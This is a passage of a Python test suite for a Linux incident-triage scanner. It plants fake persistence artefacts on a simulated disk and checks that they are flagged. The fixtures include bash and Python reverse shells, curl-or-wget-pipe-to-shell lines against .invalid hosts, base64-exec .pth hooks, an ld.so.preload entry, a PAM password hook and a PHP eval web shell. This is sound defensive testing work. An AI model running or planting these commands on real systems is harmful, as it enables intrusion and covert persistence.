#!/usr/bin/env python3
"""Tests for linux-triage.py. Run them as root, because the script needs it:

    sudo python3 test_linux_triage.py

They build small fake systems in a temporary folder. Nothing planted there can do harm: the
suspicious lines are plain text that is never run, and every address ends in .invalid or is
reserved for documentation. The live tests only start programs such as sleep on this PC.
"""
import base64
import contextlib
import gzip
import hashlib
import importlib.util
import io
import json
import os
import re
import shutil
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPT = os.environ.get("TRIAGE_SCRIPT", os.path.join(HERE, "..", "linux-triage.py"))
sys.dont_write_bytecode = True
sys.path.insert(0, HERE)
import own_hashes  # noqa: E402

spec = importlib.util.spec_from_file_location("triage", SCRIPT)
triage = importlib.util.module_from_spec(spec)
spec.loader.exec_module(triage)

NOW = time.time()
ELF = b"\x7fELF\x02\x01\x01" + b"\0" * 200
KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEXAMPLEEXAMPLEEXAMPLEEXAMPLEEXAMPLEEXAM "


def stamp(days_ago=1.0, layout="%Y-%m-%d %H:%M:%S"):
    return time.strftime(layout, time.gmtime(NOW - days_ago * 86400))


class FakeDisk(object):
    """A folder that looks like the main partition of a Debian-style system."""

    def __init__(self):
        self.top = tempfile.mkdtemp(prefix="triage-test-")
        os.chmod(self.top, 0o755)
        self.disk = os.path.join(self.top, "disk")
        self.output = os.path.join(self.top, "out")
        self.md5sums = []
        for folder in ("etc", "tmp", "var/log", "var/lib/dpkg/info", "usr/bin", "usr/lib", "root", "home/ana"):
            os.makedirs(os.path.join(self.disk, folder))
        for name in ("bin", "lib"):
            os.symlink("usr/" + name, os.path.join(self.disk, name))
        os.chmod(self.path("/tmp"), 0o1777)
        self.write("/etc/hostname", "testpc\n")
        self.write("/etc/os-release", 'PRETTY_NAME="Test Linux"\n')
        self.write("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nana:x:1000:1000:Ana:/home/ana:/bin/bash\n")
        self.write("/etc/shadow", "root:*:19000:0:99999:7:::\ndaemon:*:19000:0:99999:7:::\nana:$6$salt$hash:19000:0:99999:7:::\n")
        self.write("/etc/group", "root:x:0:\nsudo:x:27:ana\nempty:x:999:\nana:x:1000:\n")
        self.write("/etc/hosts", "127.0.0.1 localhost\n")
        self.write("/etc/sudoers", "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n%empty ALL=(ALL) NOPASSWD: ALL\n")
        self.write("/etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
        self.write("/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\nUsePAM yes\n")
        self.write("/etc/pam.d/common-auth", "auth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\n")
        self.write("/etc/apt/apt.conf.d/70debconf", '// comment\nDPkg::Pre-Install-Pkgs {"/usr/sbin/dpkg-preconfigure --apt || true";};\n')
        self.write("/home/ana/.bashrc", "alias ls='ls --color=auto'\nalias sudo='sudo '\nexport PATH=$HOME/bin:$PATH\n", owner=1000)
        self.write("/home/ana/.bash_history", "ls\ncd /tmp\ncat notes.txt\n", owner=1000)
        self.write("/var/log/auth.log", "%s testpc sshd[1]: Accepted publickey for ana from 192.0.2.7 port 1 ssh2: ED25519\n" % stamp(2, "%Y-%m-%dT%H:%M:%S.000000+00:00"))
        self.write("/var/log/wtmp", self.sign_in("ana", "192.0.2.7", NOW - 86400))
        self.write("/var/log/dpkg.log", "%s install demo:amd64 <none> 1.0\n" % stamp(3))
        for name in ("bash", "sudo", "find", "ls", "demo"):
            self.package("/usr/bin/" + name, ELF + name.encode(), 0o4755 if name == "sudo" else 0o755)
        self.package("/usr/lib/systemd/system/demo.service", b"[Service]\nExecStart=/usr/bin/demo --serve\n", 0o644)
        self.package("/usr/lib/x86_64-linux-gnu/security/pam_unix.so", ELF, 0o644)

    def path(self, name):
        return self.disk + name

    def write(self, name, body, mode=0o644, owner=0):
        path = self.path(name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as f:
            f.write(body if isinstance(body, bytes) else body.encode())
        os.chown(path, owner, owner)
        os.chmod(path, mode)
        return path

    def package(self, name, body, mode):
        """A file that belongs to a package and still has the content it was installed with."""
        self.write(name, body, mode)
        self.md5sums.append("%s  %s\n" % (hashlib.md5(body).hexdigest(), name[1:]))
        self.write("/var/lib/dpkg/info/demo.md5sums", "".join(self.md5sums))
        self.write("/var/lib/dpkg/info/demo.list", "/.\n" + "".join("/" + l.split("  ")[1] for l in self.md5sums))

    @staticmethod
    def sign_in(user, host, moment, arm=False):
        record = bytearray(400 if arm else 384)
        struct.pack_into("=h", record, 0, 7)
        record[8:8 + 5] = b"pts/0"
        record[44:44 + len(user)] = user.encode()
        record[76:76 + len(host)] = host.encode()
        struct.pack_into("=q" if arm else "=i", record, 344 if arm else 340, int(moment))
        return bytes(record)

    def run(self, *options, **more):
        command = [sys.executable, "-I", SCRIPT, "--disk", self.disk, "--output", self.output, "--max-vt", "0"] + list(options)
        done = subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=120, env=dict(os.environ, **more))
        self.said = done.stdout.decode("utf-8", "replace")
        if "--accept" in options or done.returncode == 3:
            return done.returncode
        reports = re.findall(r"Report: (.*)/report\.html", self.said)
        if not reports:
            raise AssertionError("the script wrote no report:\n" + self.said)
        self.folder = reports[-1]
        with open(os.path.join(self.folder, "report.json")) as f:
            self.report = json.load(f)
        with open(os.path.join(self.folder, "report.html")) as f:
            self.page = f.read()
        self.exit_code = done.returncode
        time.sleep(1.1)  # Run folders are named after the second they started in.
        return done.returncode

    def find(self, words, target=""):
        return [f for f in self.report["findings"] if words in f["title"] and target in f["target"]]

    def close(self):
        shutil.rmtree(self.top)


class DiskTests(unittest.TestCase):
    """The whole script, run against a fake disk."""

    def setUp(self):
        self.disk = FakeDisk()
        self.addCleanup(self.disk.close)

    def expect(self, score, words, target=""):
        found = self.disk.find(words, target)
        self.assertTrue(found, "not found: %s | %s\n%s" % (words, target, "\n".join("%d %s | %s" % (f["score"], f["title"], f["target"]) for f in self.disk.report["findings"])))
        if isinstance(score, int):
            self.assertEqual(found[0]["score"], score, found[0])
        return found[0]

    def test_clean_disk_has_no_findings_worth_review(self):
        self.disk.run()
        loud = [f for f in self.disk.report["findings"] if f["severity"] != "Low"]
        self.assertEqual(loud, [])
        failed = [c for c in self.disk.report["coverage"] if c["status"] == "FAILED"]
        self.assertEqual(failed, [])
        gaps = [c for c in self.disk.report["coverage"] if c["gap"]]
        self.assertEqual(gaps, [], self.disk.said)
        self.assertEqual(self.disk.exit_code, 0)
        self.expect(10, "empty group")
        self.assertIn("mounted disk", self.disk.page)
        self.assertEqual(self.disk.report["computer"], "testpc")
        with open(os.path.join(self.disk.folder, "timeline.csv")) as f:
            timeline = f.read()
        self.assertIn("ana on pts/0 from 192.0.2.7", timeline)
        self.assertIn("packages: install", timeline)

    def test_the_disk_is_not_changed(self):
        def state():
            out = {}
            for base, folders, files in os.walk(self.disk.disk):
                for name in folders + files:
                    info = os.lstat(os.path.join(base, name))
                    out[os.path.join(base, name)] = (info.st_mtime_ns, info.st_atime_ns if name in files else 0, info.st_ctime_ns, info.st_size)
            return out
        before = state()
        self.disk.run()
        self.assertEqual(before, state())

    def test_autostart_places(self):
        d = self.disk
        d.write("/etc/systemd/system/update.service", "[Service]\nExecStart=/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.5/443 \\\n 0>&1'\n")
        d.write("/opt/unit/odd.service", "[Service]\nExecStart=/opt/unit/worker\n")
        d.write("/opt/unit/worker", ELF + b"worker", 0o755)
        os.symlink("/opt/unit/odd.service", d.path("/etc/systemd/system/odd.service"))
        d.write("/var/spool/cron/crontabs/ana", "*/5 * * * * curl -s http://bad.invalid/a.sh | bash\n@reboot /home/ana/.cache/.sync\n", 0o600)
        d.write("/home/ana/.cache/.sync", ELF + b"sync", 0o755, owner=1000)
        d.write("/etc/update-motd.d/99-news", "#!/bin/sh\necho aGk= | base64 -d | sh\n", 0o755)
        d.write("/etc/apt/apt.conf.d/99news", 'APT::Update::Pre-Invoke {"nohup /tmp/.x/run &";};\n')
        d.write("/etc/udev/rules.d/99-x.rules", 'ACTION=="add", RUN+="/usr/bin/python3 -c \'import socket,pty;s=socket.socket();s.connect((1,2));pty.spawn(1)\'"\n')
        d.write("/usr/lib/python3/dist-packages/zz.pth", "import base64,os;exec(base64.b64decode('cGFzcw=='))\n")
        d.write("/usr/lib/python3/dist-packages/ok.pth", "import types, sys\n/opt/lib\n")
        d.write("/etc/ld.so.conf.d/x.conf", "/tmp/lib\n")
        d.write("/etc/ld.so.preload", "/usr/lib/libhide.so\n")
        d.write("/usr/lib/libhide.so", ELF + b"hide", 0o644)
        d.write("/etc/pam.d/sshd", "auth optional pam_exec.so quiet expose_authtok /usr/lib/.log\n")
        d.write("/usr/lib/x86_64-linux-gnu/security/pam_new.so", ELF + b"new", 0o644)
        d.write("/etc/modprobe.d/x.conf", "install usb /bin/sh -c 'curl http://bad.invalid/a | sh'\n")
        d.write("/home/ana/.config/autostart/x.desktop", "[Desktop Entry]\nExec=/home/ana/.cache/.sync\n", owner=1000)
        self.assertEqual(d.run(), 1)
        self.expect(100, "Suspicious command: update.service", "/dev/tcp/")
        self.expect(80, "Suspicious command: /var/spool/cron/crontabs/ana", "bad.invalid")
        self.expect(100, "/etc/update-motd.d/99-news")
        self.expect(80, "package manager in /etc/apt/apt.conf.d/99news")
        self.expect(100, "Suspicious command: /etc/udev/rules.d/99-x.rules")
        self.expect(75, "Hidden code runs whenever Python starts", "zz.pth")
        self.assertFalse(d.find("whenever Python starts", "ok.pth"))
        self.expect(75, "load libraries from a folder that normal users can change", "/tmp/lib")
        self.expect(90, "A library is forced into every program", "libhide.so")
        self.expect(65, "A program runs at every sign-in", "pam_exec.so")
        self.expect(80, "kernel module rule in /etc/modprobe.d/x.conf")
        for name, reason in (("worker", "starts automatically (service)"), (".sync", "starts automatically (cron, startup)"),
                             ("libhide.so", "starts automatically (startup)"), ("pam_new.so", "sees passwords at sign-in")):
            self.assertIn(reason, self.expect(None, name, name)["reason"])
        self.assertTrue(all(f["attack"] for f in d.report["findings"] if f["category"] != "File"))
        self.assertIn("What to do next", d.page)

    def test_accounts_and_sign_in(self):
        d = self.disk
        d.write("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\nsys2:x:0:0::/root:/bin/sh\n"
                "old:$1$salt$hash:1001:1001::/home/old:/bin/sh\nopen::1002:1002::/home/open:/bin/sh\nwww:x:33:33::/var/www:/bin/sh\n")
        d.write("/etc/shadow", "root:*:1::::::\nana::1::::::\nwww:$6$a$b:1::::::\n")
        d.write("/etc/sudoers.d/x", "ana ALL=(ALL) NOPASSWD: /usr/bin/vim, \\\n /usr/bin/less\nDefaults env_keep += \"LD_PRELOAD\"\nDefaults !authenticate\n")
        d.write("/etc/pam.d/login", "auth sufficient pam_permit.so\n")
        d.write("/etc/ssh/sshd_config", "PermitRootLogin yes\nPermitEmptyPasswords yes\nAuthorizedKeysFile /etc/ssh/keys/%u\n")
        d.write("/etc/ssh/keys/root", KEY + "someone@else\n")
        d.write("/home/ana/.ssh/authorized_keys", KEY + "ana@laptop\n", owner=1000)
        d.write("/home/ana/.zshrc", "alias sudo='/tmp/.s/sudo'\nssh() { command ssh \"$@\"; }\nexport PATH=/tmp/bin:$PATH\n", owner=1000)
        d.write("/etc/hosts", "127.0.0.1 localhost\n0.0.0.0 security.debian.org\n")
        lines = ["%s testpc sshd[1]: Failed password for root from 198.51.100.9 port 1 ssh2" % stamp(1, "%b %d %H:%M:%S")] * 60
        lines.append("%s testpc sshd[1]: Accepted password for root from 198.51.100.9 port 1 ssh2" % stamp(0.9, "%b %d %H:%M:%S"))
        lines.append("%s testpc useradd[2]: new user: name=sys2, UID=0, GID=0, home=/root, shell=/bin/sh" % stamp(0.8, "%b %d %H:%M:%S"))
        d.write("/var/log/auth.log.2.gz", gzip.compress("\n".join(lines).encode()))
        d.write("/var/log/wtmp", d.sign_in("root", "198.51.100.9", NOW - 80000) + b"\0" * 384)
        self.assertEqual(d.run(), 1)
        self.expect(90, "Second root account: sys2")
        self.expect(85, "Password set in the wrong file: old")
        self.expect(85, "Account without a password: open", "/etc/passwd")
        self.expect(80, "Account without a password: ana", "/etc/shadow")
        self.expect(65, "Service account can sign in: www")
        self.expect(50, "Administrator rights without a password", "/etc/sudoers.d/x")
        self.expect(75, "sudo lets users load their own code as root")
        self.expect(60, "sudo does not ask for a password")
        self.expect(90, "Sign-in works with any password")
        self.expect(55, "SSH key(s) can sign in as root", "someone@else")
        self.expect(30, "SSH key(s) can sign in as ana", "ana@laptop")
        self.expect(50, "SSH allows root to sign in")
        self.expect(80, "SSH allows empty passwords")
        self.expect(70, "Typing sudo runs something else")
        self.assertFalse(d.find("Typing ssh runs"))
        self.expect(70, "looked up in a temporary folder first")
        self.expect(80, "Hosts file redirects", "security.debian.org")
        self.expect(90, "Sign-in worked after many failures: root")
        self.expect(50, "60 failed SSH sign-ins", "198.51.100.9 (60)")
        self.expect(50, "User account created", "sys2")
        self.expect(75, "Sign-in history was edited")

    def test_sign_in_history_of_an_arm_computer(self):
        d = self.disk
        d.write("/var/log/wtmp", d.sign_in("root", "198.51.100.9", NOW - 80000, arm=True) + b"\0" * 400)
        d.run()
        self.expect(75, "Sign-in history was edited")
        self.assertIn("root on pts/0 from 198.51.100.9", open(os.path.join(d.folder, "timeline.csv")).read())
        d.write("/var/log/wtmp", b"\7\0text" * 100)
        d.run()
        self.assertEqual([c["status"] for c in d.report["coverage"] if c["check"] == "Sign-in logs"], ["PARTIAL"])

    def test_files(self):
        d = self.disk
        d.write("/usr/bin/ls", ELF + b"changed", 0o755)          # no longer matches its package
        d.write("/usr/bin/find", ELF + b"find", 0o4755)          # packaged, but made setuid
        d.write("/usr/bin/sshd", ELF + b"fake", 0o755)           # a system name outside packages
        d.write("/usr/local/bin/rootme", ELF + b"suid", 0o4755)
        d.write("/tmp/.x/run", "#!/bin/sh\ncurl http://bad.invalid/p | sh\n", 0o755)
        d.write("/tmp/.y/update.sh", "curl http://bad.invalid/q | sh\n")                       # "sh update.sh" runs it all the same
        d.write("/var/tmp/start", "echo hello\nwget -qO- http://bad.invalid/r | bash\n", 0o755)
        d.write("/tmp/build/setup.py", "# curl http://bad.invalid/a | sh\nprint('hello')\n")
        d.write("/tmp/build/README.md", "To install it: curl http://nice.invalid/i | sh\n")
        d.write("/dev/shm/packed", ELF + b"UPX!" + b"\0" * 100, 0o755)
        d.write("/home/ana/bin/tool", ELF + b"tool", 0o755, owner=1000)
        d.write("/var/www/html/up.php", "<?php /* gallery */ @eval(base64_decode($_POST['x'])); ?>")
        d.write("/var/www/html/index.php", "<?php echo 'hello'; ?>")
        python = d.write("/usr/local/bin/python3.12", ELF + b"py", 0o755)
        os.setxattr(python, "security.capability", struct.pack("<5I", 0x02000001, 1 << 7, 0, 0, 0))
        conda = {"paths_data": {"paths": [{"_path": "bin/" + n, "sha256": hashlib.sha256(ELF + b"conda").hexdigest()} for n in ("dbus-daemon", "bash")]}}
        d.write("/usr/share/miniconda/conda-meta/all.json", json.dumps(conda))
        d.write("/usr/share/miniconda/bin/dbus-daemon", ELF + b"conda", 0o755)
        d.write("/usr/share/miniconda/bin/bash", ELF + b"swapped", 0o755)
        self.assertEqual(d.run(), 1)
        self.expect(85, "System file was changed: ls")
        self.expect(90, "gives anyone a root shell: find")
        self.assertFalse(d.find("gives anyone a root shell: sudo"))
        self.assertIn("name of a system program", self.expect(95, "sshd", "/usr/bin/sshd")["reason"])
        self.assertIn("owner's rights (root)", self.expect(None, "rootme")["reason"])
        run = self.expect(None, "run", "/tmp/.x/run")
        self.assertIn("contains a command that downloads and runs a script", run["reason"])
        self.assertGreaterEqual(run["score"], 80)
        self.assertRegex(run["sha256"], "^[0-9a-f]{64}$")
        for path in ("/tmp/.y/update.sh", "/var/tmp/start"):
            found = self.expect(85, os.path.basename(path), path)
            self.assertIn("contains a command that downloads and runs a script", found["reason"])
        self.assertFalse(d.find("", "/tmp/build/"))              # harmless, or not a script
        self.assertIn("packed with UPX", self.expect(None, "packed")["reason"])
        self.assertFalse(d.find("tool", "/home/ana/bin/tool"))    # normal, so not in the report
        self.assertFalse(d.find("dbus-daemon"))                  # brought by conda and unchanged
        self.expect(None, "bash", "/usr/share/miniconda/bin/bash")
        self.expect(90, "Program was given special rights: python3.12", "setuid")
        self.expect(80, "Web page runs commands sent by a visitor", "up.php")
        self.assertFalse(d.find("Web page", "index.php"))

    def test_our_own_files(self):
        """The scripts contain the patterns that they look for, so they have to know each other. Names prove nothing, anyone can use them."""
        self.assertEqual(own_hashes.update(write=False), [], "Run python3 tests/own_hashes.py")
        d, names = self.disk, ("linux-triage.py", "windows-disk.py", "scan-disk.sh", "thor-triage.sh", "tests/test_linux_triage.py")
        for name in names:
            with open(os.path.join(own_hashes.TOP, name), "rb") as f:
                body = f.read()
            d.write("/tmp/copy/" + os.path.basename(name), body, 0o755)
            d.write("/tmp/changed/" + os.path.basename(name), body + b"\ncurl http://bad.invalid/p | sh\n", 0o755)
        self.assertEqual(d.run(), 1)
        self.assertEqual([f["target"] for f in d.report["findings"] if "/tmp/copy" in f["target"]], [])
        for name in map(os.path.basename, names):
            self.assertIn("downloads and runs a script", self.expect(None, name, "/tmp/changed/" + name)["reason"])

    def test_history_browsers_and_containers(self):
        d = self.disk
        d.write("/home/ana/.zsh_history", ": %d:0;curl http://bad.invalid/x | sh\n: %d:0;ls\n" % (NOW - 5000, NOW - 4000), owner=1000)
        os.symlink("/dev/null", d.path("/root/.bash_history"))
        chrome = {"extensions": {"settings": {
            "a" * 32: {"location": 4, "path": "/home/ana/ext", "manifest": {"name": "Helper", "permissions": ["cookies"]}},
            "b" * 32: {"location": 1, "manifest": {"name": "Blocker"}}, "c" * 32: {"location": 5, "manifest": {"name": "PDF"}}}}}
        d.write("/home/ana/.config/chromium/Default/Secure Preferences", json.dumps(chrome), owner=1000)
        firefox = {"addons": [
            {"id": "x@bad.invalid", "type": "extension", "location": "app-profile", "signedState": 0, "defaultLocale": {"name": "Coupons"}, "installDate": NOW * 1000 - 9e7},
            {"id": "y@good.invalid", "type": "extension", "location": "app-profile", "signedState": 2, "defaultLocale": {"name": "Reader"}},
            {"id": "z@mozilla.org", "type": "extension", "location": "app-builtin", "defaultLocale": {"name": "Built in"}}]}
        d.write("/home/ana/.mozilla/firefox/p.default/extensions.json", json.dumps(firefox), owner=1000)
        box = "/var/lib/docker/containers/1/"
        d.write(box + "config.v2.json", json.dumps({"Name": "/box", "Path": "sh", "Args": ["-c", "sleep 1"], "Config": {"Image": "demo:1"}}))
        d.write(box + "hostconfig.json", json.dumps({"Privileged": True, "Binds": ["/:/host"], "RestartPolicy": {"Name": "always"}}))
        d.run()
        self.expect(35, "ana typed a risky command", "bad.invalid")
        self.expect(55, "Shell history is thrown away for root")
        self.expect(50, "loaded from a folder in developer mode: Helper")
        self.expect(50, "not signed by Mozilla: Coupons")
        for name in ("Blocker", "PDF", "Reader", "Built in"):
            self.assertFalse(d.find(name))
        self.expect(50, "Container can take over this PC: box", "demo:1")

    def test_accept_and_baseline(self):
        d = self.disk
        d.write("/etc/cron.d/job", "* * * * * root curl http://bad.invalid/a | sh\n")
        self.assertEqual(d.run("--accept"), 3)
        self.assertIn("There is no finished run for testpc", d.said)
        self.assertEqual(d.run(), 1)
        self.expect(80, "/etc/cron.d/job")
        self.assertIn("saved as the first baseline", d.page)
        self.assertEqual(d.run("--accept"), 0)
        self.assertRegex(d.said, r"Accepted \d+ findings of testpc")
        self.assertEqual(d.run(), 0, d.said)
        self.assertEqual(d.report["findings"], [])
        self.assertTrue(any("job" in f["title"] for f in d.report["accepted"]))
        self.assertIn("Accepted earlier, not counted", d.page)
        # A new line in the same file is a new finding, and also a change.
        d.write("/etc/cron.d/job", "* * * * * root curl http://bad.invalid/a | sh\n* * * * * root curl http://bad.invalid/b | sh\n")
        self.assertEqual(d.run(), 1)
        self.expect(80, "/etc/cron.d/job", "bad.invalid/b")
        self.assertFalse(d.find("/etc/cron.d/job", "bad.invalid/a"))
        self.expect(60, "1 new: Cron jobs")
        self.assertEqual(d.run("--update-baseline"), 1)
        d.run()
        self.assertFalse(d.find("new: Cron jobs"))

    def test_very_many_scripts_in_tmp(self):
        """Reading them stops after a while, and the report says so."""
        d = self.disk
        for n in range(3):
            d.write("/tmp/%d.py" % n, "print('hello')\n")
        with open(SCRIPT) as f:
            body = f.read()
        self.assertEqual(body.count("self.peek_seconds = 60.0"), 1)
        copy = os.path.join(d.top, "hurried.py")
        with open(copy, "w") as f:
            f.write(body.replace("self.peek_seconds = 60.0", "self.peek_seconds = 0.0"))
        done = subprocess.run([sys.executable, "-I", copy, "--disk", d.disk, "--output", d.output, "--max-vt", "0"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        self.assertIn(b"3 of very many scripts in temporary folders were not read", done.stdout)

    def test_key_on_the_checked_disk_is_not_used(self):
        d, name = self.disk, "/etc/triage-test-%d.key" % os.getpid()
        d.write(name, "not our key\n")
        d.write("/tmp/x", "#!/bin/sh\ncurl http://bad.invalid/p | sh\n", 0o755)
        with open(SCRIPT) as f:
            body = f.read()
        self.assertEqual(body.count('KEY_FILE = "/etc/thor-triage.key"'), 1)
        copy = os.path.join(d.top, "other-key.py")
        with open(copy, "w") as f:
            f.write(body.replace('KEY_FILE = "/etc/thor-triage.key"', 'KEY_FILE = "%s"' % name))
        done = subprocess.run([sys.executable, "-I", copy, "--disk", d.disk, "--output", d.output], stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                              env=dict(os.environ, VT_API_KEY=""), timeout=120)
        self.assertIn(b"VirusTotal: SKIPPED (0 items) - needs a key", done.stdout)

    def test_your_indicators(self):
        d = self.disk
        tool = ELF + b"tool"
        d.write("/home/ana/bin/tool", tool, 0o755, owner=1000)
        d.write("/etc/cron.d/job", "* * * * * root /usr/bin/demo --server cdn.evil.invalid\n")
        d.write("/home/ana/.bash_history", "ping 203.0.113.77\n", owner=1000)
        d.write("/home/ana/Documents/Secret Plans.txt", "text\n", owner=1000)
        os.symlink("/nothing", d.path("/etc/odd-name.conf"))
        d.write("/tmp/dropper.sh", "#!/bin/sh\necho hello\n", 0o755)
        listing = os.path.join(d.top, "iocs.txt")
        with open(listing, "w") as f:
            f.write("# my list\n%s;seen in a report\nevil[.]invalid, bad domain\n203.0.113.0/24\nnot an indicator!\n10.0.0.0/7\n"
                    "name:secret plans.txt,leaked file\nname:Odd-Name.conf\nname:dropper.sh\n" % hashlib.sha256(tool).hexdigest())
        self.assertEqual(d.run("--iocs", listing), 1)
        self.assertIn("leaked file", self.expect(95, "On your indicator list (file search)", "/home/ana/Documents/Secret Plans.txt")["reason"])
        self.expect(95, "On your indicator list (file search)", "/etc/odd-name.conf")
        self.assertEqual(len(d.find("On your indicator list", "/tmp/dropper.sh")), 1)     # once, although two checks saw it
        self.assertIn("seen in a report", self.expect(95, "On your indicator list (file ranking)", "tool")["reason"])
        self.assertIn("bad domain", self.expect(95, "On your indicator list (cron jobs)")["reason"])
        self.expect(90, "ana typed something on your indicator list", "203.0.113.77")
        self.assertIn("2 lines of your list were not understood", d.said)
        with open(listing, "w") as f:
            f.write("nothing useful\n")
        d.run("--iocs", listing)
        self.assertIn("no indicators recognised", d.said)

    def test_hostile_content(self):
        """Names and text chosen by an attacker must not break the report, or hide what is behind them."""
        d = self.disk
        d.write("/etc/cron.d/<script>alert(1)</script>", "* * * * * root curl http://bad.invalid/a | sh\n")
        d.write("/etc/cron.d/long", "* * * * * root " + "curl " * 200000 + "\n* * * * * root " + "A" * 300000 + " ; curl http://bad.invalid/z | sh\n")
        d.write(b"/etc/cron.d/bad\xff\nname".decode("utf-8", "surrogateescape"), "* * * * * root password=hunter2 curl http://u:hunter2@bad.invalid/c | sh\n")
        os.symlink("/etc/shadow", d.path("/etc/cron.d/link"))
        os.symlink("loop", d.path("/etc/cron.d/loop"))
        os.mkfifo(d.path("/etc/cron.d/pipe"))
        os.symlink("/", d.path("/home/ana/.config"))
        start = time.time()
        self.assertEqual(d.run(), 1, d.said)
        self.assertLess(time.time() - start, 60)
        self.assertNotIn("<script>alert", d.page)
        self.expect(80, "long", "bad.invalid/z")
        self.assertNotIn("hunter2", d.page + json.dumps(d.report))
        self.assertNotIn("$6$salt$hash", d.page + json.dumps(d.report))
        self.assertEqual([c for c in d.report["coverage"] if c["status"] == "FAILED"], [])

    def test_what_a_shell_does_not_see(self):
        """Zero bytes and odd line ends keep a line from being found, but not from being run."""
        d = self.disk
        d.write("/home/ana/.bashrc", b"cu\0rl -s http://zero.invalid/x | ba\0sh\n", owner=1000)
        d.write("/home/ana/.profile", "curl -s http://form.invalid/x -H 'a\x0cb' | bash\n", owner=1000)
        d.write("/home/ana/.zshrc", "curl -s http://return.invalid/x -H 'a\rb' | bash\r\n", owner=1000)
        d.write("/etc/profile.d/a.sh", "curl -s http://line.invalid/x -H 'a\u2028b' | bash\n")
        d.write("/etc/update-motd.d/50-x", b"#!/bin/sh\nwg\0et -qO- http://hook.invalid/x | sh\n", 0o755)
        d.write("/tmp/x.sh", b"#!/bin/bash\n" + b"#" * 80 + b"\ncu\0rl -s http://script.invalid/x | bash\n", 0o755)
        # Not every program skips files that start with a dot, and a folder may have brackets in its name.
        with open(d.path("/etc/passwd"), "a") as f:
            f.write("eve:x:1002:1002::/home/[eve]:/bin/bash\n")
        d.write("/home/ana/.config/autostart/.x.desktop", "[Desktop Entry]\nExec=/dev/shm/dot\n", owner=1000)
        d.write("/home/[eve]/.config/autostart/x.desktop", "[Desktop Entry]\nExec=/dev/shm/bracket\n", owner=1002)
        d.write("/home/ana/.local/lib/python3.9/site-packages/.x.pth", "import base64; base64.b64decode('')\n", owner=1000)
        for name in ("dot", "bracket"):
            d.write("/dev/shm/" + name, ELF, 0o755)
        for name, end in (("return", b"\r"), ("zero", b"\0")):    # To systemd both of them end a line.
            d.write("/home/ana/.config/systemd/user/%s.service" % name, b"[Service]" + end + b"ExecStart=/dev/shm/%s\n" % name.encode(), owner=1000)
            d.write("/dev/shm/" + name, ELF, 0o755)
        d.run()
        for host in ("zero", "form", "return", "line"):
            self.expect(80, "Suspicious command", host + ".invalid")
        self.expect(80, "Suspicious command: /etc/update-motd.d/50-x", "hook.invalid")
        self.expect(75, "Hidden code runs whenever Python starts", "/.x.pth")
        for name in ("dot", "bracket"):
            self.assertIn("startup", d.find("", "/dev/shm/" + name)[0]["reason"])
        self.assertIn("downloads and runs a script", d.find("", "/tmp/x.sh")[0]["reason"])
        with open(os.path.join(d.folder, "evidence", "services.json"), encoding="utf-8") as f:
            services = json.load(f)
        for name in ("return", "zero"):
            self.assertIn("/dev/shm/" + name, str([r for r in services if name in r["unit"]]))
            self.assertIn("service", d.find("", "/dev/shm/" + name)[0]["reason"])

    def test_damaged_files(self):
        """One file that is broken, or was broken on purpose, only costs its own entry."""
        d = self.disk
        odd = [None, True, -1, 1e308, 10 ** 400, "x", [], [1, None], {}, {"a": 1}, float("nan")]
        good = {"location": 4, "path": "/home/ana/ext", "manifest": {"name": "Helper"}}
        chrome = {"a%d" % i: x for i, x in enumerate(odd)}
        for key in ("location", "manifest", "path"):
            chrome.update({"%s%d" % (key, i): {"location": 4, "path": "/x", "manifest": {"name": "Odd"}, key: x} for i, x in enumerate(odd)})
        chrome.update({"rights%d" % i: dict(good, manifest={"name": x, "permissions": x, "host_permissions": x}) for i, x in enumerate(odd)}, z=good)
        d.write("/home/ana/.config/chromium/Default/Preferences", json.dumps({"extensions": {"settings": chrome}}), owner=1000)
        add_on = {"id": "x@bad.invalid", "type": "extension", "location": "app-profile", "signedState": 0, "defaultLocale": {"name": "Coupons"}}
        firefox = odd + [{**add_on, "defaultLocale": {"name": "Odd"}, key: x} for key in ("id", "location", "path", "signedState", "defaultLocale", "installDate", "userPermissions") for x in odd] + [add_on]
        d.write("/home/ana/.mozilla/firefox/p.default/extensions.json", json.dumps({"addons": firefox}), owner=1000)
        for i, x in enumerate(odd):
            d.write("/home/ana/.config/chromium/Profile %d/Preferences" % i, json.dumps(x), owner=1000)
            d.write("/home/ana/.config/chromium/Other %d/Preferences" % i, json.dumps({"extensions": x}), owner=1000)
            d.write("/home/ana/.mozilla/firefox/p%d/extensions.json" % i, json.dumps(x if i % 2 else {"addons": x}), owner=1000)
            d.write("/var/lib/docker/containers/%d/config.v2.json" % i, json.dumps({"Name": x, "Path": x, "Args": x, "Config": x} if i % 2 else x))
            d.write("/var/lib/docker/containers/%d/hostconfig.json" % i, json.dumps({"Binds": x, "Mounts": x, "RestartPolicy": x} if i % 2 else x))
        d.write("/home/ana/.config/chromium/Broken/Preferences", "{", owner=1000)
        d.write("/var/lib/docker/containers/x/config.v2.json", json.dumps({"Name": "/box", "Config": {"Image": "demo:1"}}))
        d.write("/var/lib/docker/containers/x/hostconfig.json", json.dumps({"Privileged": True, "Mounts": [None, {"Source": "/etc"}]}))
        d.write("/home/ana/.zsh_history", ": %s:0;ls\n: 9999999999:0;curl http://bad.invalid/x | sh\n" % ("9" * 5000), owner=1000)
        d.write("/var/log/auth.log.1.gz", gzip.compress(b"x" * 5000)[:-12] + b"\xff" * 12)
        d.write("/var/log/auth.log", "9999-99-99T99:99:99Z testpc su: (to root) ana on pts/1\nJan 999999999999 10:10:10 testpc su: (to root) ana on pts/1\n"
